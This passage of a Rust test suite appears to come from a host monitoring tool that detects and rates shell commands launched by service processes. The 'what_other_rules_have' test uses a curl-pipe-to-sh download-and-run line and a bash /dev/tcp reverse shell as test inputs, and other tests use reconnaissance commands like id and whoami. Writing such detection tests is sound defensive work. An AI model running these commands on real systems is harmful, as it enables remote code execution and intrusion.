            .judge(&w.cfg, all.iter(), &mut w.memory, &host, NOW, w.at);
        assert_eq!(asked.get(), 4);
    }

    #[test]
    fn a_thousand_listeners_of_one_user() {
        let mut w = World::new();
        let mut all: Vec<ProcInfo> = (100..1100).map(node).collect();
        for p in &mut all {
            p.user = "bob".into();
        }
        all.push(node(5000));
        w.homes = all.iter().map(|p| (p.pid, container(1))).collect();
        w.look(&all);
        assert!(w.apps.of(5000, 5000).is_some());
        assert_eq!(w.apps.seen.len(), LOOKS as usize + 1);
        w.look(&all);
        assert_eq!(w.apps.seen.len(), 2 * LOOKS as usize + 1);
        w.look(&[]);
        assert!(w.apps.seen.is_empty());
    }

    #[test]
    fn not_more_than_so_many() {
        let app = node(10);
        let mut w = World::with(&app);
        // All of one pass is one finding.
        let all: Vec<ProcInfo> = (0..40u32)
            .map(|n| {
                let c = |n: u32| char::from(b'a' + (n % 26) as u8);
                let tool = format!("tool-{}{}", c(n), c(n / 26));
                shell(900 + n, &app, &["sh", "-c", &tool])
            })
            .collect();
        let above = [&app];
        let starts: Vec<(ProcInfo, &[&ProcInfo])> =
            all.iter().map(|s| (s.clone(), &above[..])).collect();
        let f = w.starts(&starts);
        assert_eq!(f.len(), 1);
        assert!(f[0].title.contains("40 commands"), "{}", f[0].title);
        assert!(w.starts(&starts).is_empty());
        // Three findings a day; what is worse has room of its own.
        let told: Vec<_> = ["a", "b", "c", "d"]
            .iter()
            .map(|l| w.severity(&app, l))
            .collect();
        assert_eq!(told, [MEDIUM, MEDIUM, None, None]);
        assert_eq!(w.severity(&app, "id"), HIGH);
        w.now += DAY;
        assert_eq!(w.severity(&app, "d"), MEDIUM);

        // One that fetches from anywhere.
        let mut w = World::with(&app);
        for n in 0..12u8 {
            w.lives(&app, 1);
            let line = format!("curl https://{}.example.com/", char::from(b'a' + n));
            let want = if n < 10 { MEDIUM } else { None };
            assert_eq!(w.severity(&app, &line), want, "{}", n);
        }

        // No application pushes another out.
        let mut known = Known::default();
        known.meet("first".into(), NOW);
        for n in 0..500 {
            known.meet(format!("x{}", n), NOW);
        }
        assert!(known.apps.len() <= MAX_APPS + 1 && known.apps.contains_key("first"));
        // Those there is no room for are never known for long.
        for n in 0..20 {
            known.meet("last".into(), NOW + n * DAY);
            known.meet("first".into(), NOW + n * DAY);
        }
        let days = |id| known.days(id, NOW + 19 * DAY);
        assert_eq!((days("first"), days("last"), days(OTHERS)), (19, 0, 0));
    }

    /// An application in a loop: one entry of each kind, whatever it runs.
    #[test]
    fn a_flood_between_two_passes() {
        let app = node(10);
        let mut w = World::with(&app);
        let word = |n: u32| {
            let letter = |n: u32| char::from(b'a' + (n % 26) as u8);
            format!("tool-{}{}{}", letter(n), letter(n / 26), letter(n / 676))
        };
        let line = |n: u32| format!("id; {}; {} '{}'", word(n), word(n + 1), "y".repeat(3000));
        let all: Vec<ProcInfo> = (0..2000)
            .map(|n| shell(900 + n, &app, &["sh", "-c", &line(n)]))
            .collect();
        let all: Vec<Captured> = all.iter().map(|s| captured(s, &[&app])).collect();
        let mut new = New {
            app: w.apps.seen[&(10, 10)].clone().unwrap(),
            service: &app,
            signs: Vec::new(),
            ran: Vec::new(),
        };
        for c in &all {
            one_start(&w.cfg, c, &app, true, false, &mut new);
        }
        assert_eq!((new.signs.len(), new.ran.len()), (1, MOST_NEW));
        assert_eq!(w.severity(&app, "id"), HIGH);
    }

    #[cfg(target_os = "linux")]
    #[test]
    fn whose_children_are_waited_for() {
        WAITS.lock().unwrap().push(u32::MAX);
        assert!(worth_a_wait("/usr/bin/id", u32::MAX));
        assert!(!worth_a_wait("/usr/bin/id", u32::MAX - 1));
        assert!(!worth_a_wait("/usr/lib/jvm/x/lib/jspawnhelper", u32::MAX));
    }

    #[test]
    fn what_other_rules_have() {
        let app = node(10);
        let mut w = World::with(&app);
        for l in [
            "curl https://example.com/x | sh",
            "bash -i >& /dev/tcp/192.0.2.1/4444 0>&1",
        ] {
            assert_eq!(w.severity(&app, l), None, "{}", l);
        }
        // What the administrator allowed.
        w.cfg = Config::parse("[[allow.service_shells]]\nservice = \"node\"\ncommand = \"id\"")
            .unwrap();
        assert_eq!(w.severity(&app, "id"), None);
        assert_eq!(w.severity(&app, "id; whoami"), HIGH);
        // It is a service by now.
        let gunicorn = p(10, 1, "/usr/local/bin/node", "gunicorn").named("gunicorn");
        assert_eq!(w.severity(&gunicorn, "sudo -l"), None);
    }

    #[test]
    fn what_is_kept() {
        let old: Memory = serde_json::from_str("{\"learned\": true}").unwrap();
        assert!(old.apps.apps.is_empty());
        let app = node(10);
        let mut w = World::with(&app);
        w.runs(&app, "uname");
        assert!(w.memory.take_changed() && !w.memory.take_changed());
        let text = serde_json::to_string(&w.memory).unwrap();
        w.memory = serde_json::from_str(&text).unwrap();
        assert_eq!(w.severity(&app, "uname"), None);
        assert_eq!(w.severity(&app, "id"), HIGH, "known for as long as before");
        // (Once a day, not on every pass.)
        w.look(std::slice::from_ref(&app));
        w.memory.take_changed();
        w.look(std::slice::from_ref(&app));
        assert!(!w.memory.take_changed());
        // (And not at all while the clock is not set.)
        w.now = 1000;
        w.look(std::slice::from_ref(&app));
        assert!(!w.memory.take_changed());
        w.memory.start_over();
        assert!(w.memory.apps.apps.is_empty());
        w.now = NOW;
        w.serve(&[(&node(11), container(1))]);
        assert!((w.memory.apps.apps).contains_key("container node /app/server.js 3000"));

        // The clock was not set, or ran ahead.
        let mut known = Known::default();
        known.meet("a".into(), 1000);
        assert!(known.take_changed());
        known.meet("a".into(), 1000);
        assert!(!known.take_changed());
        known.meet("a".into(), NOW + 900 * DAY);
        for n in 0..3 {
            known.meet("a".into(), NOW + n * DAY);
        }
        assert_eq!(known.days("a", NOW + 2 * DAY), 2);
    }
}
